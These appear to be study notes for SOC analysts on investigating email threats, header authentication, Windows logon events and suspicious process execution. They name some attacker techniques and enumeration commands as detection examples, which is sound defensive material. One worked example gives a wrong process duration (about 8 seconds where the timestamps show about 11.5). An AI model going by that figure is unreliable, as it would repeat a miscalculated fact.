---
title: "Effective Threat Investigation — Complete Notes and Interview Scenarios"
date: "2026-12-01"
tags:
  - "Threat Investigation"
  - "Email Analysis"
  - "Windows"
  - "PowerShell"
  - "Persistence"
  - "Lateral Movement"
  - "Interview Prep"
note: "A chapter-by-chapter investigation handbook covering email threats, headers, Windows event logs, logons, process execution, PowerShell, persistence, and lateral movement, with interview scenarios."
dir: auto
---

# **Chapter 1: Investigating Email Threats**
Concepts
├── Labs
├── Investigation Methodology
├── Mitigation
├── Artifacts
├── MITRE
└── Interview Scenarios

## Concepts

## **1. Initial Access & Infection Vectors**
* **Initial Access Vector**: The technical or social engineering pathway an attacker uses to gain their first foothold inside an enterprise network.
* **Phishing Dominance**: According to the IBM Security X-Force report, **41% of initial compromise attempts** leverage phishing (via weaponized attachments or malicious links).
* **Why Attackers Prefer Phishing**:
  * **Reconnaissance Efficiency**: Attackers easily harvest target email addresses during reconnaissance using LinkedIn, job postings, third-party subscriptions, dark web leaks, Wayback Machine archives, or marketing databases (e.g., ZoomInfo).
  * **Low Cost & High ROI**: Sending mass or targeted emails requires minimal infrastructure investment.
  * **Human Exploitation**: Phishing directly targets human trust and psychology, bypassing traditional perimeter network firewalls.

---

## **2. Core Email Threat Types**

### **A. Spearphishing Attachment**
Attackers send targeted emails containing weaponized files designed to execute malicious code or harvest credentials:
* **Malicious Office Documents**: Exploit macros, DDE, or vulnerabilities to launch process chains (e.g., `excel.exe` spawning scripting tools).
* **Malicious PDF Files**: Embed malicious JavaScript, exploits, or embedded links.
* **Compressed Files (`.zip`, `.7z`, `.rar`)**: Used to package executable malware; often encrypted with a password included in the email body to bypass automated sandbox inspection.
* **ISO Images (`.iso`)**: Mount as virtual drives on Windows, bypassing Mark-of-the-Web (MOTW) controls and traditional antivirus file scanners.
* **HTML Files (`.html`)**: Local login pages disguised as legitimate brand portals (e.g., Microsoft, SharePoint, DHL) to harvest credentials offline.

### **B. Spearphishing Link**
Hyperlinks embedded within email bodies intended to:
* Direct victims to fake credential harvesting login portals (e.g., Microsoft Outlook/SharePoint impersonation).
* Trick users into downloading secondary malware payloads hosted on external file-sharing or cloud hosting sites.

### **C. Blackmail / Sextortion Email**
* **Mechanics**: Extortion messages claiming that the victim's device has been compromised, demanding payment in cryptocurrency (e.g., Bitcoin).
* **Technique**: Attackers frequently spoof the victim's own address in the `From:` header to trick the recipient into believing their email account or host is under attacker control.

### **D. Business Email Compromise (BEC)**
* **Mechanics**: Scams targeting corporate executives or financial personnel with access to wire transfers or sensitive financial data.
* **Execution**: Leverages email thread hijacking or look-alike domains to convince employees to alter bank account details or execute unauthorized payments (e.g., the Gold Galleon maritime campaign).

---

## **3. Attacker Evasion & Social Engineering Techniques**

### **A. Detection Evasion Techniques**
* **Newly Registered Domains (NRDs)**: Creating fresh domains without prior malicious reputation to bypass domain blacklists.
* **Clean SMTP Servers**: Relaying messages through non-blacklisted SMTP IPs.
* **Abusing Trusted Cloud Hosting**: Staging phishing subdomains on legitimate cloud hosting platforms (e.g., `appspot.com`, `[suspicious link removed]`) so URLs pass reputation checks.
* **Sandbox Evasion**:
  * **Password Protection**: Encrypting compressed attachments and placing the password in the email text.
  * **Execution Delays / Sleep Routines**: Pausing execution to exceed sandbox evaluation timeouts.
  * **Environment Discovery**: Checking for virtual machine (VM) artifacts or lack of human interaction before detonating.

### **B. Social Engineering Techniques**
* **Email Spoofing**: Forging email header fields (such as `From:`) to impersonate trusted partners, internal executives, or legitimate organizations (e.g., IRS, FedEx).
* **Email Thread Hijacking**: Compromising an legitimate mailbox (`victim1@organization.com`), extracting an active thread, and continuing the conversation from a look-alike domain (`victim1@organization.co`) to execute financial scam actions or deliver payloads.

---

## **4. Anatomy of Secure Email Gateway (SEG) Logs**
Secure Email Gateways act as inline perimeter controls, generating essential log attributes for triage:
* **`SMTP Server IP`**: The sending mail server's IP address.
* **`Sender Email Address`**: The declared envelope/header sender.
* **`Recipient Email Address`**: Target recipient mailbox.
* **`Email Subject`**: Subject line text (often containing urgency keywords like "Invoice", "Action Required", "Verification Required").
* **`Attached Filename`**: Name of attached files.
* **`Attached File Hash`**: MD5/SHA256 hash value of attachments.
* **`Attached URL`**: Hyperlinks extracted from the message body.
* **`Device Action`**: Action taken by the gateway (`Allowed`, `Blocked`, `Quarantined`).
* **`Block Reason`**: Specific rule or intelligence feed triggering a drop action.

---
---

# **Chapter 2: Email Flow and Header Analysis**

## Concepts
## **1. Email Flow & Server Roles**
An email traverses multiple server hops between sender and recipient:
* **MUA (Mail User Agent)**: Client software used by the sender/recipient (e.g., Outlook, Gmail web interface).
* **MSA (Mail Submission Agent)**: Specialized server accepting outgoing emails from the MUA (typically port 587) and validating message formatting.
* **MTA (Mail Transfer Agent)**: Relay servers that route emails across networks to the target domain.
* **MX (Mail Exchange Server)**: Recipient domain's border mail gateway listed in public DNS.
* **MDA (Mail Delivery Agent)**: Final storage server delivering messages to the user's mailbox (accessed via IMAP/POP3).

**Key Principle**: Each hop adds a `Received:` header line to the top of the email header containing server hostnames, IP addresses, and processing timestamps.

---

## **2. Email Header Breakdown**
Email headers are parsed **from bottom to top** (chronological order from origin to destination):

```
[Top: Final Delivery Headers / Authentication Results]
   ↑
[Middle: Intermediate Hop "Received:" Headers]
   ↑
[Bottom: Original Sender Metadata & Body Content]
```

### **A. Standard Message Content & Metadata**
* **`Date`**: Sending timestamp generated by the sender's MUA (typically in UTC).
* **`From`**: Display name and email address entered by the sender (easily manipulated/spoofed).
* **`Return-Path`**: Envelope sender (`MAIL FROM`) address specifying where bounce/error messages are returned.
* **`To`**: Recipient email address(es).
* **`Message-ID`**: Unique identifier generated by the sending mail server, ending with its FQDN (`<unique-string@domain.com>`).
* **`Subject`**: Subject line text.
* **`MIME-Version`**: Extension protocol version enabling multimedia attachments (standard value `1.0`).
* **`Content-Type`**: Format of message content (e.g., `text/plain`, `text/html`, `multipart/mixed`).
* **`Content-Transfer-Encoding`**: Specifies encoding used for transmission (e.g., `7bit`, `base64`).
* **`References`**: Chronological list of previous `Message-ID`s in a thread, tracking full conversation history.
* **`Content-Length`**: Size of the email body in bytes.

### **B. Custom X-Headers**
Custom extension headers added by mailbox providers:
* **`X-Mailer`**: Identifies the email client software or script interpreter used to generate the message.
* **`X-Originating-IP`**: Records the true originating IP address of the client device.
* **`X-YMail-OSG` / `X-Sonic-MF`**: Proprietary mailbox provider headers (e.g., Yahoo outbound spam guard indicators).

### **C. Hop Headers (`Received:`)**
Trace headers added by relaying servers, listing:
* Originating server hostname and verified connecting IP address (`Received: from ...`).
* Receiving server hostname (`by ...`).
* Protocol and encryption cipher used (e.g., ESMTPS with TLS 1.2/1.3).
* Processing date and timestamp.

---

## **3. Email Authentication Protocols**

### **A. Sender Policy Framework (SPF)**
* **Mechanism**: A public DNS TXT record published by a domain owner listing all IP addresses and hostnames authorized to send mail on behalf of that domain.
* **Evaluation**: The receiving gateway compares the connecting SMTP server IP against the domain's SPF record.
* **Qualifiers**:
  * `+` **Pass**: Authorized sender.
  * `-` **HardFail**: Explicitly unauthorized; receiving server should reject.
  * `~` **SoftFail**: Unauthorized; message should be accepted with scrutiny or sent to spam.
  * `?` **Neutral**: No explicit policy defined.

### **B. DomainKeys Identified Mail (DKIM)**
* **Mechanism**: Cryptographic signature added to email headers to guarantee message authenticity and body/header integrity.
* **Process**:
  1. The sending server hashes specified headers and the canonicalized body, encrypts the hash using its **private key**, and inserts the `DKIM-Signature` header.
  2. The receiving server fetches the public key from the sender's DNS TXT record (`[suspicious link removed]`) to decrypt and verify the signature.
* **DKIM Header Tags**:
  * `v=1`: DKIM version.
  * `a=rsa-sha256`: Hashing and encryption algorithms.
  * `c=relaxed/relaxed`: Canonicalization algorithm used for headers and body (`relaxed` vs `simple`).
  * `d=yahoo.com`: Domain claiming ownership of the key.
  * `s=s2048`: **Selector tag** specifying the specific DNS TXT record location.
  * `bh=...`: Base64-encoded hash of the canonicalized email body.
  * `h=...`: Colon-separated list of signed header fields.
  * `b=...`: The digital signature itself.

### **C. Domain-Based Message Authentication, Reporting, and Conformance (DMARC)**
* **Mechanism**: Policy enforcement and reporting protocol layered on top of SPF and DKIM.
* **DMARC Record Tags**:
  * `v=DMARC1`: DMARC protocol version.
  * `p=`: Enforcement policy when authentication fails:
    * `p=none`: Take no action; deliver email and generate reports.
    * `p=quarantine`: Send failed messages to spam/junk folders.
    * `p=reject`: Reject/drop failed messages at the gateway.
  * `pct=100`: Percentage of messages subject to policy enforcement.
  * `rua=mailto:...`: Destination address for aggregate reports.
* **DMARC Domain Alignment**:
  DMARC requires not only passing SPF/DKIM, but also matching the displayed `From:` domain (`RFC5322.From`) against:
  * The envelope `Return-Path` domain (`RFC5321.MailFrom`) for **SPF Alignment**.
  * The `d=` domain in the DKIM signature for **DKIM Alignment**.

---
# **Chapter 3: Introduction to Windows Event Logs

### Concepts

**1. Architecture & Storage**
* Default Storage Directory: `C:\Windows\System32\winevt\Logs` (stored as binary XML `.evtx` files).
* Registry Storage Key: `HKLM\SYSTEM\CurrentControlSet\Services\EventLog\<EventLogName>`.
* Format Characteristic: Binary-encoded XML format (cannot be read directly with text editors; parsed via Windows API/tools).

**2. Essential Log Channels & Core SOC Focus**

| Log Category / Channel | File Path / Name (.evtx)                              | Core SOC Evidence & Use Cases                                                               |
| ---------------------- | ----------------------------------------------------- | ------------------------------------------------------------------------------------------- |
| Security               | Security.evtx                                         | User & Auth Tracking, Account management, Object access, Process tracking                   |
| System                 | System.evtx                                           | OS Health & Services: Boot/shutdown, Service installations, Windows Firewall status changes |
| Application            | Application.evtx                                      | Third-Party Apps: Antivirus detections, database logs, and local application errors         |
| PowerShell Operational | Microsoft-Windows-PowerShell/Operational.evtx         | Script Block Logging, Module/cmdlet invocation                                              |
| PowerShell Console     | Windows PowerShell.evtx                               | Console Commands: Command-line executions via console                                       |
| Scheduled Tasks        | Microsoft-Windows-TaskScheduler/Operational.evtx      | Persistence & Execution: Task creation, triggers, and scheduled runs                        |
| RDP Sessions           | TerminalServices-LocalSessionManager/Operational.evtx | Remote Access: RDP session connects, disconnects, and reconnects                            |
| WMI Activity           | Microsoft-Windows-WMI-Activity/Operational.evtx       | Fileless Persistence: WMI event consumer & filter creations                                 |
|                        |                                                       |                                                                                             |

**3. Analysis Tool Matrix**

```
                              [ LOG ANALYSIS TOOLKIT ]
                                            │
                  ┌──────────────────────────┴──────────────────────────┐
			     ▼                                                                                                ▼
			    [ Live Machine Analysis ]                          [ Offline (.EVTX) Analysis ]
			  - Event Viewer (eventvwr.msc)                      - Event Log Explorer
				    • Built-in GUI viewer                              • Fast GUI filtering & custom parsing

			  - PsLogList (Sysinternals)                         - EvtxECmd (Eric Zimmerman)
				    • CLI live log extraction                          • Parses .evtx to CSV/JSON for SIEM

			  - Get-WinEvent / wevtutil                          - HELK SIEM Stack
				    • PowerShell parsing via FilterHashtable           • Ingests datasets for threat hunting
```

* Live Tools:
  * Event Viewer (`eventvwr.msc`): Built-in Windows GUI split into Windows Logs and Applications and Services Logs.
  * PsLogList (Sysinternals): Command-line tool to dump live logs to `.csv`, `.txt`, or `.evtx`.
  * PowerShell (`Get-WinEvent` / `wevtutil`): Built-in CLI filtering using hashtables (`-FilterHashtable`) or XML queries (`-FilterXPath`).

* Offline Tools:
  * Event Log Explorer: Third-party GUI for fast parsing and custom column filtering of extracted `.evtx` files.
  * EvtxECmd (Eric Zimmerman): High-speed CLI parser converting raw `.evtx` files into structured `.csv`, `.xml`, or `.json`.

---
# Chapter 4: Tracking Accounts Login and Management
## Concepts

### **1. Windows Account Types**

Every process, service, or login attempt in Windows executes within the security context of an account.

#### **Standard Accounts**

Accounts created for human operators to perform daily activities.

- **Local User Accounts**: Defined on a single machine; authenticated via the local SAM database.
- **Domain User Accounts**: Defined centrally in Active Directory; authenticated by Domain Controllers.
- **Primary Purpose**: Running applications and accessing resources under user-specific security tokens.

#### **Default Local System Accounts**

Built-in accounts used by the operating system to run background services and handle subsystem operations.

- **`SYSTEM` (`S-1-5-18`)**: Highest privilege local account on Windows. Owns kernel-level processes and core OS services.
- **`LOCAL SERVICE`**: A low-privilege local account used by Windows services. Unlike NETWORK SERVICE, it **cannot use the computer's credentials for remote authentication** and uses **null sessions** for network communication.
- **`NETWORK SERVICE`**: Restricted service account with minimal local rights. Authenticates to network resources using the computer's domain account credentials (`<COMPUTERNAME>$`).
- **`<COMPUTERNAME>$`**: Active Directory computer account created when a Windows computer joins a domain. Its name matches the computer's name and ends with **`$`**. It authenticates the computer to the domain, enables access to domain resources, and supports centralized management.
- **`ANONYMOUS LOGON`**: Built-in context for unauthenticated network communications without explicit credentials.

> **Remember This**: `SYSTEM` has unrestricted local privileges, `LOCAL SERVICE` / `NETWORK SERVICE` run with minimal rights, and computer accounts ending in `$` (`HOSTNAME$`) represent the host itself communicating with Active Directory.

---

### **2. Successful Logons & Logon Types (`Event ID 4624`)**

**Event ID 4624** (_An account was successfully logged on_) is logged in `Security.evtx` whenever an account authenticates successfully.

#### **Understanding Logon Types**

The **Logon Type** field specifies _how_ the user authenticated to the machine:

- **`Logon Type 2` (Interactive)**: Physical logon at the local keyboard/console.
- **`Logon Type 3` (Network)**: Accessing shared network resources (e.g., mapping an SMB share or accessing an IIS web site). Does **not** grant an interactive desktop GUI.
- **`Logon Type 7` (Unlock)**: Unlocking a locked workstation screen.
- **`Logon Type 8` (NetworkCleartext)**: Network login sending cleartext credentials (e.g., basic HTTP authentication).
- **`Logon Type 9` (NewCredentials)**: Executing a program under alternate credentials via `RunAs /netonly`.
- **`Logon Type 10` (RemoteInteractive)**: Remote Desktop Protocol (RDP) session.
- **`Logon Type 11` (CachedInteractive)**: Logging in using cached domain credentials when the Domain Controller is unreachable offline.

#### **Key Technical Distinctions**

- **Type 2 vs. Type 10**: Both provide an interactive desktop GUI, but **Type 2** requires physical presence at the machine, whereas **Type 10** arrives remotely over network RDP.
- **Type 3 vs. Type 10**: **Type 3** is background network resource access (e.g., reading a file from `\\server\share`), whereas **Type 10** establishes a full remote interactive user desktop.
- **Identifying Local vs. Domain Accounts**: Look at `New Logon -> Account Domain`. Compare the domain name with the target host's `Computer Name`. If they match, it is a **local account**; if they differ, it is a **domain account**.

### **Dual Logging for Admin Logons (`Event ID 4672`)**

Whenever an administrative account logs on, Windows logs two paired events simultaneously:

1. **`Event ID 4624`**: Logs the creation of the logon session.
2. **`Event ID 4672`** (_Special privileges assigned to new logon_): Immediately follows `4624` and enumerates the elevated privileges assigned to the user token (e.g., `SeDebugPrivilege`, `SeBackupPrivilege`, `SeTakeOwnershipPrivilege`).

---

### **3. Logon ID & Session Duration Tracking**

A **Logon ID** is a unique hexadecimal identifier (e.g., `0x89177D`) dynamically assigned by Windows to a single login session.

#### **How Logon ID Binds User Activity**

Every action taken during an active session—such as process creation (**`Event ID 4688`**), object access (**`Event ID 4657`/`4663`**), or privilege usage (**`Event ID 4672`**)—stamps the exact same `Logon ID` in its event record.

#### **Calculating Active Session Duration**

1. Extract `Logon ID` and `TimeCreated` from the initial logon event (**`Event ID 4624`** or **`4672`**).
2. Search `Security.evtx` for a subsequent logoff event—either **`Event ID 4634`** (_An account was logged off_) or **`Event ID 4647`** (_User-initiated logoff_)—that shares the **exact same Logon ID**.
3. Subtract the logon timestamp from the logoff timestamp.

> **Example**: If `4624` records `Logon ID 0x89177D` at 20:15:05 and `4634` records `Logon ID 0x89177D` at 20:18:00, the session duration was exactly 2 minutes and 55 seconds.

#### **Important Limitations**

- Session duration tracking works accurately for **interactive logons** (`Logon Types 2, 7, 10, 11`).
- For **Network Logons (`Logon Type 3`)**, the session opens and closes almost instantaneously upon file access request, making logoff events appear within seconds of logon.

> **Remember This**: A Logon ID identifies a _single session_, not a user account. If user `pbeesly` opens two separate RDP connections, Windows generates two completely different Logon IDs.

---

### **4. Failed Logons & Hexadecimal Error Codes (`Event ID 4625`)**

**Event ID 4625** (_An account failed to log on_) records authentication failures in `Security.evtx`.

The `Failure Information` section contains:

- `Failure Reason`: Text description.
- `Status`: General error code.
- `Sub Status`: Hexadecimal code defining the precise technical reason for failure.

#### **Key Hexadecimal Failure Codes**

- **`0xC0000064` (Username does not exist)**

    - _Meaning_: The account name entered is not present in Active Directory or the local SAM database.
    - _SOC View_: High-threat indicator of **username guessing** or **enumeration attacks**.
- **`0xC000006A` (Misspelled or bad password)**

    - _Meaning_: The account exists, but an incorrect password was supplied.
    - _SOC View_: Standard user typo **OR** an active **brute-force / password spraying** attempt against a valid user account.
- **`0xC0000234` (Account locked out)**

    - _Meaning_: The account exceeded the maximum failed logon threshold set by organizational Group Policy.
    - _Associated Event_: Triggers **`Event ID 4740`** (_A user account was locked out_), which reveals the originating host name in the `Caller Computer Name` field.

> **Memory Aid**: Ending in **`64`** = User missing (`4` looking for a user). Ending in **`6A`** = Wrong password (`A` for Attempted password).

---

### **5. Endpoint Logons vs. Domain Controller Validation Events**

Understanding where an event is recorded is critical for SOC triage:

- **Endpoint Events (`4624` / `4625`)**: Logged on the workstation or server where the user entered credentials or connected remotely.
- **Validation Events**: Logged on the **Authenticating Authority** that verified the credentials (a Domain Controller for domain accounts; the local machine for local accounts).

#### **NTLM Credential Validation (`Event ID 4776`)**

Logged on the DC or local SAM whenever NTLM credentials are validated (_The domain controller attempted to validate the credentials for an account_).

- Uses the **exact same hexadecimal error codes** as `4625` Sub Status (e.g., `0xC0000064` = User missing, `0xC000006A` = Bad password).

#### **Kerberos Validation Events (`4768`, `4769`, `4771`)**

When Kerberos is used in a domain, the Domain Controller records separate events for each ticket phase:

- **`Event ID 4768` (TGT Requested)**: Kerberos Authentication Service (AS) issued a Ticket Granting Ticket.
- **`Event ID 4769` (Service Ticket Requested)**: User presented a TGT to request a Ticket Granting Service (TGS) ticket for a specific resource (e.g., file share, SQL server).
- **`Event ID 4771` (Kerberos Pre-Authentication Failed)**: Credential validation failed on the DC during initial pre-authentication.

#### **Key Kerberos Failure Codes (`Event ID 4771`)**

- **`0x6` (Client not found)**: User account does not exist in Active Directory (corresponds to NTLM `0xC0000064`).
- **`0x18` (Pre-authentication info invalid)**: Wrong password supplied for a valid domain user (corresponds to NTLM `0xC000006A`).
- **`0x12` (Account restricted)**: Account disabled, expired, locked out, or logging in outside allowed logon hours.
- **`0x25` (Clock skew too great)**: Workstation clock is out of sync with the Domain Controller by more than 5 minutes (Kerberos replay protection).
	- **Explaining**: Kerberos uses timestamps to help protect authentication against replay attacks. If the workstation's clock differs too much from the DC's clock, Kerberos authentication may fail.

---

### **6. Account Lifecycle & Group Management Tracking**

#### **Account Lifecycle Events**

Windows audits user account modifications in `Security.evtx`:

- **`Event ID 4720`**: A user account was created.
- **`Event ID 4722`**: A user account was enabled.
- **`Event ID 4724`**: Password reset attempt.
- **`Event ID 4725`**: A user account was disabled.
- **`Event ID 4726`**: A user account was deleted.
- **`Event ID 4738`**: Account attributes changed.
- **`Event ID 4767`**: Account unlocked.
- **`Event ID 4740`**: Account locked out.
	- Inspect the 4740 event's available fields, especially **Caller Computer Name**, to help identify the computer associated with the lockout. Then correlate it with the surrounding authentication events.

#### **Security Group Management (Privilege Tracking)**

Adding users to groups modifies their effective security rights:

- **`4728` / `4729`**: Member added to / removed from a **Global Group** (e.g., _Domain Admins_).
- **`4732` / `4733`**: Member added to / removed from a **Local Group** (e.g., _Administrators_).
- **`4756` / `4757`**: Member added to / removed from a **Universal Group**.

#### **Crucial Investigation Relationship**

**`Event ID 4720`** records that a new account was created, but **it does not list the account's permissions**.

To maintain persistence or escalate privileges, attackers create a backdoor account (**`4720`**) and immediately add it to a privileged group (**`4728`** or **`4732`**).

> **Remember This**: Never close an account creation investigation by looking at `Event ID 4720` alone. Always correlate `4720` with subsequent group membership addition events (`4728`, `4732`, `4756`) to determine what security privileges were actually assigned.

---
# **Chapter 5: Investigating Suspicious Process Execution Using Windows Event Logs**

## **1. Windows Processes & Core Attributes**

A **Windows process** is a program running in background memory carrying out operating system operations, applications, or user tasks[3]. Each process operates within its own dedicated memory space with allocated system resources[3].

### **Core Process Attributes**

Every process has six defining characteristics [73–74]:

- **Process Name**: The filename of the program running in the background[4].
- **Process ID (PID)**: A unique, dynamically assigned numeric identifier for each active process[4].
- **Process Path**: The specific file system directory where the executable resides and launched from[5].
- **Username / User Context**: Identifies the user account and associated security privileges under which the process executes[5].
- **Command-Line Arguments**: The switches, options, and parameters passed to the process telling it what actions to execute[5].
- **Parent Process**: The existing process that spawned and initialized the newly created process[5].

---

## **2. Process Types & Standard Process Baselines**

Processes are categorized into:

- **Standard Windows Processes**: Developed by Microsoft and present by default to handle core system operations (boot, logins, background services)[6].
- **Non-Standard Windows Processes**: Third-party applications, custom in-house tools, or unauthorized software/malware[6].

### **Standard Process Baselines Table**

|Process Name|Expected Path|User Context|Instances|Expected Parent|Core Function|
|---|---|---|---|---|---|
|**System**[7]|N/A[7]|`SYSTEM`[7]|One[7]|N/A[7]|Kernel-mode process responsible for threads running in kernel mode[7].|
|**smss.exe**[7]|`%Systemroot%\System32\`[8]|`SYSTEM`[8]|1 Master + 1 per new session[8]|`System`[8]|Session Manager; first user-mode process; initializes sessions, `csrss.exe`, `wininit.exe`, and `winlogon.exe`[7].|
|**csrss.exe**[8]|`%Systemroot%\System32\`[8]|`SYSTEM`[8]|1 per session[8]|Created by `smss.exe` (hidden/N/A in tools)[8][9]|Client Server Runtime Subsystem; manages threads and imports Windows API DLLs[8].|
|**wininit.exe**[9]|`%Systemroot%\System32\`[9]|`SYSTEM`[9]|One[9]|Created by `smss.exe` (hidden/N/A in tools)[9]|Initializes Session 0, launching `services.exe` and `lsass.exe`[9].|
|**services.exe**[10]|`%Systemroot%\System32\`[10]|`SYSTEM`[10]|One[10]|`wininit.exe`[10]|Service Control Manager; loads and launches background Windows services and drivers[10].|
|**svchost.exe**[10]|`%Systemroot%\System32\`[11]|`SYSTEM`, `LOCAL SERVICE`, `NETWORK SERVICE`[11]|Many[11]|`services.exe`[11]|Host Process for Windows Services; runs service DLLs using the `-k` parameter[10].|
|**lsass.exe**[12]|`%Systemroot%\System32\`[12]|`SYSTEM`[13]|One[13]|`wininit.exe`[13]|Local Security Authentication Service; validates domain/local logins and enforces security policies[12].|
|**winlogon.exe**[13]|`%Systemroot%\System32\`[13]|`SYSTEM`[13]|1 per interactive session[14]|Created by `smss.exe` (hidden/N/A in tools)[14]|Handles interactive logins/logoffs; launches `LogonUI.exe` and passes credentials to `lsass.exe`[13].|
|**LogonUI.exe**[14]|`%Systemroot%\System32\`[15]|`SYSTEM`[15]|One or more[15]|`winlogon.exe`[15]|Displays the user login interface and captures entered credentials[14].|
|**explorer.exe**[15]|`%Systemroot%\` (e.g., `C:\Windows\`)[15]|Logged-in user[15]|1 per interactive user[15]|N/A (independent)[16]|Provides desktop GUI, taskbar, file manager, and access to applications[15].|
|**RuntimeBroker.exe**[11]|`%Systemroot%\System32\`[11]|Logged-in user[11]|One or more[11]|`svchost.exe`[12]|Proxies permissions between Windows Universal apps and security/privacy settings[11].|

---

## **3. Windows Process Tracking Events (`Security.evtx`)**

Microsoft audits process lifecycles via two core Security log events:

- **Event ID 4688**: A new process has been created [87–88].
- **Event ID 4689**: A process has exited[16][17].

### **A. Anatomy of Event ID 4688**

Event ID 4688 is divided into three sections[18]:

#### **1. Creator Subject**

Identifies the user account and logon session that initiated the process (or owns the parent process) [89–90]. Contains `Security ID`, `Account Name`, `Account Domain`, and `Logon ID`[18].

#### **2. Target Subject**

Identifies the user context under which the newly spawned process will execute[19].

- **Empty Field Mechanism**: If the process runs under the **same user context** as the parent process (`Creator Subject`), the fields in `Target Subject` are left blank/empty [90–91]. They only populate if a security context transition occurs (e.g., elevation or `RunAs`)[19].
!Figure 5.5 – Empty Target Subject section fields
#### **3. Process Information**

The most critical section for threat investigation[20]:

- **New Process ID**: Hexadecimal identifier of the newly launched process instance (used to track subsequent actions or exit events)[21].
- **New Process Name**: Full file path and executable name of the newly created binary[21].
- **Creator Process ID**: Hexadecimal Process ID of the parent process that spawned this child[22].
- **Creator Process Name**: Full file path and executable name of the parent process[22].
- **Process Command Line**: The full execution string, switches, and parameters[23].
- **Mandatory Label**: The process integrity level enforced by Windows Mandatory Integrity Control (MIC)[24]:

|Integrity SID|RID (Hex)|Integrity Level|Security Meaning & Boundary|
|---|---|---|---|
|`S-1-16-0`|`0x00000000`|**Untrusted**|Completely untrusted code (anonymous)[25].|
|`S-1-16-4096`|`0x00001000`|**Low**|Sandboxed processes (e.g., web browsers, restricted apps)[25].|
|`S-1-16-8192`|`0x00002000`|**Medium**|Standard user execution context[25].|
|`S-1-16-8448`|`0x00002100`|**Medium Plus**|Elevated medium integrity[25].|
|`S-1-16-12288`|`0x00003000`|**High**|Elevated administrative privileges (e.g., UAC elevated prompt)[25].|
|`S-1-16-16384`|`0x00004000`|**System**|OS kernel, core drivers, and system services[25].|
|`S-1-16-20480`|`0x00005000`|**Protected Process**|Core system defense components (e.g., protected `lsass.exe`)[25].|

> **Process Command Line Auditing Prerequisite**: By default, the `Process Command Line` field in Event ID 4688 is blank[23]. To capture command strings, an administrator must enable the Group Policy setting: `Computer Configuration | Administrative Templates | System | Audit Process Creation | Include command line in process creation events` [96–97].

---

### **B. Process Duration Tracking (`4688` + `4689`)**

**Event ID 4689** (_A process has exited_) captures `Process ID`, `Process Name`, and `Exit Status`[17].

#### **How to Calculate Execution Duration:**

1. Locate the creation event (**Event ID 4688**) and note its timestamp and **New Process ID** (e.g., `0x1738`)[26].
2. Locate the exit event (**Event ID 4689**) sharing the exact same **Process ID** (e.g., `0x1738`)[26].
3. Subtract the creation timestamp from the exit timestamp[26].

> **Example from the Book (APT29 Analysis)**: `Event ID 4688` logged `powershell.exe` (`NewProcessId: 0x1738`) at `19:56:15.939`[26]. `Event ID 4689` logged `powershell.exe` (`ProcessId: 0x1738`) at `19:56:27.468`[26]. **Calculation**: Total execution duration was approximately **8 seconds**, strongly indicating that PowerShell was invoked transiently to execute a specific script or payload rather than an interactive user session[26].

---

## **4. Suspicious Process Execution Techniques**

### **A. Hiding in Plain Sight (Masquerading)**

Attackers evade detection by disguising malicious binaries as trusted standard system processes[27]:

1. **Lookalike Typo Names**: Naming malware with slight variations of standard names (e.g., `svch0st.exe`, `scvhost.exe`, `lssas.exe`)[27].
2. **Path Masquerading**: Using the exact legitimate process name, but executing from an unauthorized directory (e.g., a process named `svchost.exe` running out of `C:\Windows\` instead of `C:\Windows\System32\`)[27][28].
3. **Parent Anomaly in Masquerading**: When a disguised binary is spawned by an improper parent (e.g., `svchost.exe` spawned by `cmd.exe` instead of `services.exe`)[28].

_Reference Resource_: **EchoTrail** (`https://www.echotrail.io/`) can be queried by filename or hash to review expected paths, typical parent processes, and behavioral baselines [104–105].

---

### **B. Living Off The Land (LOTL)**

Adversaries leverage pre-installed, digitally signed, and trusted Windows operating system utilities to achieve their objectives without downloading external malware[29].

- **Common Binaries Abused**: `powershell.exe`, `cmd.exe`, `rundll32.exe`, `net.exe`, `net1.exe`, `wmic.exe`, `reg.exe`, `ipconfig.exe`, `schtasks.exe`[29][30].
- **Investigation Approach**: Because the executable itself is legitimate and trusted, detection relies entirely on inspecting **Process Command Line** arguments [105–106].
    - _Example from the Book_: An attacker running `net.exe user` or `net1.exe user /domain` to perform internal host and Active Directory user enumeration[31].
- _Reference Resource_: The **LOLBAS Project** (Living Off The Land Binaries, Scripts, and Libraries) indexes these binaries along with their malicious functions and MITRE ATT&CK mappings[32].

---

### **C. Suspicious Parent-Child Relationships & Process Trees**

#### **1. Weaponized Office Documents**

- Threat actors deliver weaponized attachments (e.g., Word or Excel with malicious VBA macros or DDE)[33].
- **Anomaly**: Office processes (`winword.exe` or `excel.exe`) appearing as the **Creator Process Name** spawning system shells or script interpreters (`cmd.exe`, `powershell.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe`)[33][34].

#### **2. Process Injection**

- Threat actors inject shellcode into legitimate processes (such as `svchost.exe` or `explorer.exe`) to execute actions under a trusted context and evade security monitoring[35].
- **Anomaly**: A core system process spawning unexpected discovery or scripting tools[35].
    - _Example from the Book_: `svchost.exe` acting as the parent process spawning `cmd.exe /C find.bat`, which subsequently executes `find.exe` commands to enumerate Active Directory groups, users, and domain trust relationships[35].

---

### **D. Reconstructing a Process Tree**

A process tree shows the execution hierarchy from the root launcher to all subsequent child and grandchild processes [110–111].

#### **Reconstruction Algorithm:**

1. Identify the suspicious child process's **New Process ID** and **Creator Process ID** from Event ID 4688 [110–111].
2. Search backward: Find the earlier Event ID 4688 where **New Process ID** equals the **Creator Process ID** of your current event to identify the parent[36].
3. Search forward: Find subsequent Event ID 4688 logs where **Creator Process ID** matches the current event's **New Process ID** to identify child processes spawned by it[36].

```
                     [ Initial Suspicious Binary ]
                     File:  C:\ProgramData\victim\cod.3aka3.scr
                     PID:   0x214c
                                │
                                ▼  (spawns child)
                     [ Intermediate Shell ]
                     Parent PID: 0x214c
                     File:       C:\Windows\System32\cmd.exe
                     New PID:    0xad4
                                │
                                ▼  (spawns child)
                     [ Payload Execution ]
                     Parent PID: 0xad4
                     File:       C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
                     New PID:    0x1738

```

_(As demonstrated in the APT29 dataset from the book, tracing_ _0x214c_ _→_ _0xad4_ _→_ _0x1738_ _links the_ _.scr_ _screensaver directly to final PowerShell execution) [111–112]._

---

### **E. Suspicious Process Paths & Attacker Working Directory**

Legitimate standard Windows executables have predictable paths (primarily `C:\Windows\System32\`)[10][37]. Executables launching from user-writable directories warrant immediate triage[38].

#### **1. Common Suspicious Paths:**

- User profile directories: `C:\Users\

---
# Chapter 6: Investigating PowerShell Event Logs

## 1. PowerShell Basics & Why Attackers Love It

### What is PowerShell?

